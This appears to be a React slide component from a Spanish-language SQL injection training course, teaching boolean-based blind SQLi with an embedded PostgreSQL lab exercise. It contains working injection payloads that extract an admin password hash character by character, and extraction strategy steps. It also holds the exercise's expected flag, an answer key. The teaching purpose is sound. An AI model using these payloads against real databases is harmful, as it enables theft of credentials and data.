import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { SqlConsole } from '@/components/SqlConsole';
import { Target, Lightbulb, Binary, ChevronRight } from 'lucide-react';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface ExerciseSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideBlindBoolean({ number, total, executeFn, schema, ready }: ExerciseSlideProps) {
  return (
    <SlideShell
      section="Ataques Inferenciales"
      title="Blind SQLi — Boolean-Based"
      subtitle="Extracción bit a bit mediante preguntas de respuesta Sí/No"
      number={number}
      total={total}
      accent="amber"
    >
      <div className="grid lg:grid-cols-[1fr_1.1fr] gap-5">
        <div className="space-y-4">
          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h3 className="text-sm font-semibold text-white mb-2 flex items-center gap-2">
              <Binary className="w-4 h-4 text-amber-400" /> Inferencia binaria
            </h3>
            <p className="text-xs text-slate-400 leading-relaxed">
              La app <strong className="text-slate-200">no muestra datos ni errores</strong>. Solo puedes
              observar si la query devuelve resultados o no. Formulas <strong className="text-slate-200">preguntas
              booleanas</strong>: "¿El primer carácter del password del admin es mayor que 'M'?" Si es
              verdadero, aparecen productos; si es falso, no aparece nada.
            </p>
          </div>

          <CodeBlock
            title="Construcción de la pregunta booleana"
            variant="danger"
            code={`-- Query original:
SELECT name FROM products
WHERE category = 'Peripherals'

-- Payload del atacante:
' AND (SELECT substring(password_hash, 1, 1)
      FROM users WHERE username='admin')
      > 'm' --

-- TRUE  → muestra productos
-- FALSE → sin productos`}
            highlightLines={[6, 7, 8, 9, 10, 11]}
          />

          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h4 className="text-xs font-semibold text-slate-300 mb-2">Búsqueda binaria: O(log₂ n)</h4>
            <p className="text-xs text-slate-400 leading-relaxed mb-2">
              Para un carácter ASCII (62 posibilidades): ~6 preguntas en lugar de 62.
            </p>
            <div className="flex items-center gap-2 text-xs font-mono text-slate-500">
              <span className="text-amber-400">32</span>
              <ChevronRight className="w-3 h-3" />
              <span className="text-slate-400">¿&gt; 79?</span>
              <ChevronRight className="w-3 h-3" />
              <span className="text-amber-400">80</span>
              <ChevronRight className="w-3 h-3" />
              <span className="text-slate-400">¿&gt; 99?</span>
              <ChevronRight className="w-3 h-3" />
              <span className="text-green-400">= 83 ('S')</span>
            </div>
          </div>
        </div>

        <div className="space-y-3">
          <div className="rounded-xl border border-amber-800/40 bg-amber-950/10 p-4">
            <div className="flex items-start gap-3">
              <Target className="w-5 h-5 text-amber-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-sm font-semibold text-amber-400 mb-1">Ejercicio 3</h4>
                <p className="text-xs text-slate-400 leading-relaxed mb-1">
                  La app solo muestra "encontrado" o "no encontrado". Sin datos visibles.
                </p>
                <p className="text-xs text-slate-400">
                  <strong className="text-amber-400">Objetivo:</strong> Extrae <code className="font-mono text-amber-300">sqli_flag_2</code> carácter por carácter.
                </p>
              </div>
            </div>
          </div>

          <div className="rounded-xl border border-blue-800/40 bg-blue-950/10 p-4">
            <div className="flex items-start gap-3">
              <Lightbulb className="w-4 h-4 text-blue-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-xs font-semibold text-blue-400 mb-1.5">Estrategia</h4>
                <div className="space-y-1">
                  {[
                    "Verifica: ' AND 1=1 -- vs ' AND 1=2 --",
                    "Longitud: ' AND length(...) = N --",
                    "Extrae: ascii(substring(..., pos, 1)) > N",
                    "Búsqueda binaria por cada carácter",
                  ].map((step, i) => (
                    <div key={i} className="flex items-start gap-2 text-xs text-slate-400">
                      <ChevronRight className="w-3 h-3 text-blue-500 flex-shrink-0 mt-0.5" />
                      <code className="font-mono text-slate-300">{step}</code>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>

          {ready ? (
            <SqlConsole
              executeFn={executeFn}
              schema={schema}
              title="Boolean-Based Blind — Laboratorio"
              initialQuery={`-- Condición TRUE: muestra productos
SELECT name FROM products WHERE category = 'Peripherals' AND 1=1;

-- Condición FALSE: sin productos
SELECT name FROM products WHERE category = 'Peripherals' AND 1=2;

-- Extrae el flag:
SELECT name FROM products WHERE category = 'Peripherals'
  AND ascii(substring((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_2'), 1, 1)) > 50;`}
              expectedFlag="SQLI{bl1nd_b00l34n_3xf1ltr4t10n}"
              hint="substring() + ascii() para extraer carácter a carácter"
              height="h-40"
            />
          ) : (
            <div className="glass rounded-xl p-8 text-center text-slate-500 text-sm">Cargando PostgreSQL...</div>
          )}

          <div className="grid grid-cols-3 gap-2">
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Tipo</div>
              <div className="text-xs font-mono text-amber-400 mt-0.5">Inferential</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Complejidad</div>
              <div className="text-xs font-mono text-blue-400 mt-0.5">O(log₂ n)</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Flag</div>
              <div className="text-xs font-mono text-green-400 mt-0.5">sqli_flag_2</div>
            </div>
          </div>
        </div>
      </div>
    </SlideShell>
  );
}
